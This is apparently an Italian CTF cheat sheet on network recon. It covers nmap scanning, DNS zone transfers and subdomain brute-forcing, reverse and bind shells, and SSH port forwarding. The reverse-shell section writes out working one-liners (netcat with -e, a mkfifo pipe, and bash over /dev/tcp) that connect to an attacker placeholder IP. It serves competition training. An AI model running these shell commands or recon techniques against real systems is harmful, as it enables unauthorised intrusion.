---
tags:
  - network
  - recon
  - nmap
  - dns
  - ssh-tunneling
  - shells
---

# 🌐 Network – Recon, DNS, Netcat & Port Forwarding

← Torna a [[00_INDEX_GARA]]

> [!info] Quando aprire questo file
> Quando hai un **IP target**, devi fare **scansione porte TCP/UDP (`nmap`)**, verificare porte locali (`ss`), interrogare un **server DNS (`dig`/`dnsenum`)**, testare Virtual Host HTTPS/SNI (`curl --resolve`), interagire con servizi testuali (`nc`), gestire shell o creare **tunnel/proxy (`ssh -L/-R/-D`, `socat`)**.

**Mappa rapida:** [[#1. Scansione Porte & Servizi (`nmap` & `nc`)]] · [[#2. DNS Enumeration (`dig` & `dnsenum`)]] · [[#3. Reverse Shell & Bind Shell]] · [[#4. SSH, Port Forwarding & Proxy (`-L`, `-R`, `-D`, `socat`)]]

---

## 1. Scansione Porte & Servizi (`nmap` & `nc`)

```bash
# Scansione standard con script di default (-sC), versioni (-sV) e SYN scan (-sS)
nmap -sC -sV -sS 192.168.14.117

# Scansione di un range di porte alte / non standard
nmap -p 62260-65535 192.168.14.97

# Scansione veloce su TUTTE le 65535 porte TCP
nmap -p- --min-rate 2000 -T4 <IP>

# Scansione rapida porte UDP principali (se TCP non dà risultati)
sudo nmap -sU --top-ports 50 <IP>

# Salta il ping iniziale (se il target blocca ICMP)
nmap -Pn <IP>

# Connessione diretta a un servizio testuale / banner grabbing
nc 192.168.14.115 9007

# Verificare porte locali in ascolto sulla macchina (ss è sempre presente anche senza netstat)
ss -tulpn
netstat -tulpn
```

### HTTP Recon rapido da CLI (`curl`)
```bash
# Richiesta con Host header specifico (per Virtual Host HTTP sullo stesso IP)
curl -H "Host: sup3r.s3cr3t-b4ck3nd.vdsizone.transfer" http://192.168.14.96

# Per HTTPS con Virtual Host / SNI su IP specifico
curl -k --resolve admin.target.lab:443:192.168.14.96 https://admin.target.lab/

# Testare metodi HTTP alternativi (es. TRACE)
curl -v -X TRACE http://192.168.14.99:8080
```

---

## 2. DNS Enumeration (`dig` & `dnsenum`)

```bash
# Interrogare un server DNS specifico per record TXT (spesso contengono flag/token)
dig @192.168.14.98 vdsilab.local txt

# Zone Transfer DNS (AXFR) — se consentito scarica TUTTI i record e sottodomini!
dig @192.168.14.95 vdsisecurity.lab axfr

# Zone Transfer su porta DNS non standard (es. 58053)
dig @192.168.14.16 vdsi-corp.xyz -p 58053 axfr

# Bruteforce sottodomini contro un DNS specifico
dnsenum vdsisecurity.lab --dnsserver 192.168.14.95 -f /usr/share/seclists/Discovery/DNS/subdomains-top1million-5000.txt
```

---

## 3. Reverse Shell & Bind Shell

> Generatore interattivo online: [revshells.com](https://revshells.com) (se consentito dalle regole) — per CTF interne usa questi snippet base con `nc`.

### Reverse Shell (il target si connette al tuo PC in ascolto)
- **Sul tuo PC (listener):**
  ```bash
  nc -lvnp 4444
  ```
- **Sul target (via RCE):**
  ```bash
  nc <TUO_IP> 4444 -e /bin/bash
  ```
  *(Se `-e` non è supportato da netcat sul target: `rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc <TUO_IP> 4444 >/tmp/f` oppure `bash -c 'bash -i >& /dev/tcp/<TUO_IP>/4444 0>&1'`)*

### Bind Shell (il target apre una porta e tu ti connetti)
- **Sul target:** `nc -lvp 4444 -e /bin/bash`
- **Dal tuo PC:** `nc <IP_TARGET> 4444`

### Stabilizzare una Shell (Upgrade a PTY interattiva)
```bash
python3 -c 'import pty; pty.spawn("/bin/bash")'
```

---

## 4. SSH, Port Forwarding & Proxy (`-L`, `-R`, `-D`, `socat`)

### Connessione SSH base
```bash
ssh user@<IP_O_HOSTNAME>
ssh -i <chiave_ssh> user@<IP_O_HOSTNAME>   # ricorda: chmod 600 <chiave_ssh>
```

### Local Port Forwarding (`-L`)
*"Porta un servizio interno della rete remota sul mio `localhost`"*
```bash
ssh -L <PORTA_LOCALE>:<IP_DEST_INTERNO>:<PORTA_REMOTA> user@<IP_GATEWAY>
# Esempio: accedendo a localhost:8080 sul tuo PC parli con 192.168.0.35:80 passando da 192.168.0.45
ssh user@192.168.0.45 -L 8080:192.168.0.35:80
```

### Remote Port Forwarding (`-R`)
*"Esponi una porta del mio PC sulla macchina remota"*
```bash
# Chi si connette a 192.168.0.45:8080 viene inoltrato al tuo PC su localhost:4444
ssh user@192.168.0.45 -R 8080:localhost:4444
```

### Proxy / Relay Alternativi (`ssh -D`, `socat`)
```bash
# SOCKS5 proxy dinamico via SSH (poi configura proxychains / browser su 127.0.0.1:1080)
ssh -N -D 1080 user@<IP_GATEWAY>

# Forward rapido di una singola porta con socat
socat TCP-LISTEN:8080,fork TCP:192.168.0.35:80
```
